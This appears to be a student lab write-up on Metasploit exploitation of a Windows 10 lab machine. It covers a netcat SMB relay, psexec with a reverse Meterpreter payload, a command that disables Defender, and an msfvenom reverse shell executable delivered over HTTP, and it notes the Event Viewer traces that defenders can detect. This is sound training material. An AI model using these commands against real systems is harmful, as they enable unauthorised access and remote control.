# Lab 9–10 – Metasploit Modules and Client-Side Exploitation

## Objective
Set up an SMB port-pivoting Netcat relay, exploit a Windows 10 target via `psexec`, perform Meterpreter post-exploitation, examine forensic traces in Windows Event Viewer, and deliver a custom `msfvenom` payload via a client-side download/execute scenario.

## 1. SMB Port Pivoting via Netcat Relay
On Ubuntu Linux, logged in as `georgia` / `password`, then escalated:

```bash
sudo su -
```

Created a named pipe and relayed traffic from local port 3333 to the target's SMB port 445:

```bash
mknod /tmp/backpipe p
nc -nlvp 3333 0</tmp/backpipe | nc 192.168.159.141 445 1>/tmp/backpipe
```

![Step 1](screenshots/step01.png)
![Step 2](screenshots/step02.png)
![Step 3](screenshots/step03.png)

## 2. Exploiting via PsExec Module
On Kali Linux:

```
sudo msfconsole
msf > use exploit/windows/smb/psexec
msf > set PAYLOAD windows/meterpreter/reverse_tcp
msf > set RHOST 192.168.159.138
msf > set RPORT 3333
msf > set LHOST 192.168.159.128
msf > set SMBUser georgia
msf > set SMBPass password123
msf > show options
```

On Windows, disabled Defender's real-time protection to allow the exploit to succeed:
```powershell
PS C:\> Set-MpPreference -DisableRealtimeMonitoring $true
```

![Step 4](screenshots/step04.png)
![Step 5](screenshots/step05.png)
![Step 6](screenshots/step06.png)
![Step 7](screenshots/step07.png)

## 3. Meterpreter Session & Post-Exploitation
```
msf > sessions -l
meterpreter > sysinfo
meterpreter > getuid
meterpreter > ps
meterpreter > pwd
meterpreter > shell
```

From the dropped shell:
```
C:\> hostname
C:\> whoami
C:\> ipconfig
```

![Step 8](screenshots/step08.png)
![Step 9](screenshots/step09.png)
![Step 10](screenshots/step10.png)
![Step 11](screenshots/step11.png)
![Step 12](screenshots/step12.png)
![Step 13](screenshots/step13.png)
![Step 14](screenshots/step14.png)

## 4. File Upload via Meterpreter
On Kali:
```bash
gedit test.txt
```
```
meterpreter > upload /tmp/test.txt /tools
```
Verified the uploaded file appeared on the Windows 10 Desktop/tools folder, then exited:
```
exit   # meterpreter
exit   # msf
```

![Step 15](screenshots/step15.png)
![Step 16](screenshots/step16.png)
![Step 17](screenshots/step17.png)

## 5. Forensic Evidence in Windows Event Viewer
On Windows 10:
```
C:\> eventvwr.msc
```
- Under **Windows Logs → System**, located event ID **7045** — *"A service was installed on the system"* (created by PsExec).
- Under **Windows Logs → Security**, located event ID **4672** — *"Special privileges assigned to a new logon"*.
- In the **Details** tab, confirmed `SubjectUserName` was **Georgia** — the SMB user supplied to PsExec.

![Step 18](screenshots/step18.png)
![Step 19](screenshots/step19.png)
![Step 20](screenshots/step20.png)
![Step 21](screenshots/step21.png)
![Step 22](screenshots/step22.png)

## 6. Client-Side Payload Delivery with msfvenom
Disabled Defender again on Windows:
```powershell
PS C:\> Set-MpPreference -DisableRealtimeMonitoring $true
```

Generated a standalone reverse shell executable:
```bash
msfvenom --help
msfvenom --list formats
msfvenom -p windows/shell/reverse_tcp LHOST=192.168.159.128 LPORT=3333 -f exe > /tmp/file.exe
cd /tmp
python3 -m http.server 8000
```

Set up a multi/handler to catch the connection:
```
msfconsole
msf > use exploit/multi/handler
msf > show payloads
msf > set PAYLOAD windows/shell/reverse_tcp
msf > show options
msf > set LHOST 192.168.159.128
msf > set LPORT 3333
msf > show options
```

![Step 23](screenshots/step23.png)
![Step 24](screenshots/step24.png)
![Step 25](screenshots/step25.png)
![Step 26](screenshots/step26.png)
![Step 27](screenshots/step27.png)
![Step 28](screenshots/step28.png)
![Step 29](screenshots/step29.png)

## 7. Victim Download & Execution
On Windows 10:
- Browsed to `http://192.168.159.128:8000`.
- Right-clicked `file.exe` → **Save target as** → Desktop.
- Double-clicked `file.exe`. SmartScreen warned **"Windows protected your PC"** → clicked **More info → Run anyway**.

On Kali, the multi/handler caught the resulting session:
```
msf > sessions -l
msf > sessions -i 1
```

From the shell:
```
C:\> tasklist
```
(Ctrl+Z, `y` to background)

```
msf > sessions -h
msf > sessions -k 1
msf > exit
```

![Step 30](screenshots/step30.png)
![Step 31](screenshots/step31.png)
![Step 32](screenshots/step32.png)
![Step 33](screenshots/step33.png)
![Step 34](screenshots/step34.png)
![Step 35](screenshots/step35.png)
![Step 36](screenshots/step36.png)
![Step 37](screenshots/step37.png)
![Step 38](screenshots/step38.png)
![Step 39](screenshots/step39.png)
![Step 40](screenshots/step40.png)
![Step 41](screenshots/step41.png)
![Step 42](screenshots/step42.png)
![Step 43](screenshots/step43.png)
![Step 44](screenshots/step44.png)
![Step 45](screenshots/step45.png)
![Step 46](screenshots/step46.png)
![Step 47](screenshots/step47.png)

## Observations / Conclusion
This lab covered: SMB port pivoting, Metasploit exploitation, Meterpreter session handling, payload delivery via `msfvenom`, and forensic traces left in Windows logs. The end result was a **successful client-side exploitation**, with corroborating evidence visible in the Windows Event Viewer.

## Key Takeaways
- A Netcat relay/pipe can pivot SMB traffic between hosts that don't have direct routes to each other.
- `psexec` requires valid SMB credentials but provides a SYSTEM-level Meterpreter session.
- Disabling Windows Defender's real-time protection is often a prerequisite in lab environments for exploits/payloads to execute.
- Successful exploitation leaves forensic artifacts in Windows Event Viewer (service installation, privileged logons) that defenders can use for detection.
- `msfvenom` + a local HTTP server is a common client-side delivery technique, but modern SmartScreen warnings add a user-interaction barrier.
